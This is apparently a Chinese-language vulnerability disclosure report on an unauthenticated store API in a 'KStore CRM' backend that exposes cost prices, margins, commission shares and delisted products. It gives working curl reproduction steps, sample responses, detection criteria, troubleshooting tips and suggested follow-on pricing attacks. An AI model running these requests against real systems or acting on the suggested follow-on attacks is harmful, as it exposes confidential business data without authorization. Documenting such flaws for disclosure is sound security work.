# KStore CRM store 公共路由零凭据泄露内部成本/毛利/佣金分成

## 一、一句话结论

`/v1/stores/{slug}/*` 这一族「店铺公共路由」不校验身份，直接返回**内部商业数据**：
- 逐 SKU 的 `costPrice`（进货成本）、`costMargin` / `kstoreMargin`（各方毛利）、
  `cccCommissionAmount`（抽佣）
- 店铺级 `ccRevenueSharePercent`（Clan Chief 佣金分成 50%）、`royaltyPercent`（创意工坊版税 10%）、
  `kCashConversionRate`（积分兑换率 INR 92 / USD 1）、内部 `dpID`
- 连 `isActive:false` 的**下架商品**一起返回（前端传的 `includeInactive:false` 未生效）

而需要鉴权的业务路由（`/v1/users/b2c/vouchers/my`）仍返回 401
⇒ 泄露限定在 store 公共路由，不是全站无鉴权（干净的阴性对照）。

## 二、前置条件

1. 无需账号 / Cookie / Authorization。
2. 仅需固定请求头 `Source: website`（前端硬编码，**不是**鉴权凭据）。
3. `storeId` 是 slug 形式（`store-map` 端点可查），数字 id 会 404。

## 三、复现

```bash
B=https://<crm-backend-host>       # 例：prod-platform-<brand>-crm.<主域>
H='Source: website'

# 0) 确认 storeId 是 slug
curl -sS --noproxy '*' -H "$H" "$B/v1/stores/store-map"
# → 200 {"default":"<slug>"}

# 1) 店铺级内部配置
curl -sS --noproxy '*' -H "$H" "$B/v1/stores/<slug>/configs" -o configs.json
# → 200 20218B
#   "ccRevenueSharePercent":50
#   "royaltyPercent":10
#   "kCashConversionRate":{"INR":92,"USD":1}
#   "dpID":"76b43157-2a39-41fe-bc88-28c70803b09a"

# 2) 逐 SKU 成本与毛利 + 下架商品
curl -sS --noproxy '*' -H "$H" \
  "$B/v1/stores/<slug>/landing-pages/<page-slug>/products?limit=20" -o products.json
# → 200 94501B
#   "costPrice":99.25,"costMargin":0.75,"kstoreMargin":0.25,"margin":0.75,
#   "mrp":100,"sellingPrice":100,"cccCommissionAmount":0.5
#   并含 "isActive":false 的下架商品条目

# 3) 阴性对照
curl -sS --noproxy '*' -H "$H" "$B/v1/users/b2c/vouchers/my" -i | head -3
# → HTTP 401 {"error":"Authentication required","errCode":"UNAUTHORIZED"}
```

## 四、判据

| 观测 | 含义 |
|---|---|
| 零 Cookie 200 且响应含 `costPrice`/`costMargin`/`kstoreMargin` | 内部成本数据未授权暴露（核心） |
| 响应含 `ccRevenueSharePercent`/`royaltyPercent`/`kCashConversionRate` | 分成与兑换率配置泄露 |
| 响应含 `"isActive":false` 的条目 | 下架（未公开）商品一并泄露 |
| `/v1/users/b2c/vouchers/my` → 401 | 泄露范围限定在 store 公共路由（阴性对照） |
| `Source: website` 缺失时被拦/404 | 该头是前端分流约定，非身份凭据 |

## 五、影响

- 反推平台定价模型与真实成本结构（如 ₹100 售价 → 成本 99.25、毛利 0.25），
  可判断哪些 SKU 是引流款、哪些是高毛利款。
- 识别**未上架/已下架**商品（`isActive:false`），拿到尚不可见的产品线与发卡成本。
- 为后续定价类业务逻辑攻击（如挑毛利最低的 SKU 做零元/低价试单）提供选品依据。
- 泄露内部 `dpID`、分成比例等 B 端配置，可用于社工与商务情报。

## 六、失败时的常见原因

1. 少了 `Source: website` → 网关按来源分流，可能 404 或返回 SPA HTML。
2. 用了数字 storeId → 404；必须先用 `/v1/stores/store-map` 取 slug。
3. 打的是主站前端域名（如 `www.<主域>`）而不是 CRM 后端域名 → SPA 兜底 200 HTML，看不到 JSON。
4. `landing-pages/<page-slug>` 的 page-slug 需从主站首页/前端 chunk 里取真实值，猜不到就 404。
5. 响应已裁剪（只剩 sellingPrice/mrp）→ 厂商已修，本条不成立。